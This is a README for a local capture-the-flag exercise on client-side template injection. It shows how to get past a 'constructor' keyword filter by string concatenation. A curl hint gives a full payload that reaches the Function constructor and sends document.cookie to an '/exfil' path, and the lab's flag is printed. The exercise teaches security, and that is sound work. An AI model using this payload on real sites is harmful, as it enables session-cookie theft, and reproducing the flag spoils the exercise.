# Client-Side Template Injection — Medium

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Medium — a "constructor" substring filter on the submitted text

## Real-World Context

This mirrors a real step in AngularJS's own sandbox-hardening history:
block the specific property names every known exploit uses. The
fundamental flaw with this approach is that you're filtering the
*source text the attacker typed*, while what actually executes is
*whatever that text evaluates to* — and in a Turing-complete expression
language, those are not the same thing. String concatenation lets an
attacker construct any string they want at evaluation time, entirely
invisible to a filter that only ever sees the original submission.

## Objective

GreetMe now rejects any message containing the literal text
"constructor". Reach the `Function` constructor without ever typing
that word.

Flag: `FLAG{client_side_template_injection_concat_medium_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11602
```

Visit: `http://localhost:11602`

## Tools to Use

- **Burp Suite** (Repeater) — confirm the literal word is rejected,
  then experiment with string concatenation inside the expression
- **curl** — set the payload and trigger/poll the review

## Hints

1. Confirm `constructor.constructor(...)` is rejected outright now.
2. The filter checks your submitted TEXT. The expression inside
   `{{...}}` is live JavaScript — it can build strings at evaluation
   time that never appeared in what you submitted.
3. `'con' + 'structor'` evaluates to the string `"constructor"` — and
   neither half, on its own, matches the filter.
4. Use bracket notation with that constructed string as the property
   name: `obj['con'+'structor']` is equivalent to `obj.constructor`.

## Curl Hints

```bash
PAYLOAD="{{[]['con'+'structor']['con'+'structor'](\"fetch('/exfil?stolen='+document.cookie)\")()}}"

curl -s -X POST http://localhost:11602/render --data-urlencode "message=$PAYLOAD"

curl -s http://localhost:11602/flag-for-review
sleep 2
curl -s http://localhost:11602/check-solve
```

## What's Actually Happening (read after solving)

```js
if (/constructor/i.test(msg)) { ... }   // 🚨 checks the SUBMITTED text
// ...later, as live JS:
// []['con'+'structor']['con'+'structor'](...)()
```

`[]['con'+'structor']` accesses the array's `.constructor` property
(`Array`), and `Array['con'+'structor']` accesses `Array.constructor`
(`Function`) — exactly equivalent to the easy tier's
`constructor.constructor`, just spelled differently. No amount of
text-based filtering on untrusted input can reliably predict every
string that input could construct once it's treated as code — which is
the whole argument for never evaluating untrusted strings as code in
the first place, rather than trying to sandbox the evaluation.
